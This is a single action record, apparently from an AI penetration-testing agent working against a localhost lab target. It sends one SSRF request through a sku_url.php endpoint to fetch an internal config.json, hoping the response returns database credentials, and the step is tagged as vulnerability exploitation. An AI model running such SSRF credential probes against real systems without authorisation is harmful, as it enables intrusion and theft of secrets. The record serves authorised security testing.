# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 通过SSRF探测内部API常见数据库配置路径与文档端点

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否返回数据库凭证或配置文件内容","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/config.json","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"通过SSRF探测内部API常见数据库配置路径与文档端点","identifier":"ssrf_internal_db_config_probe","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

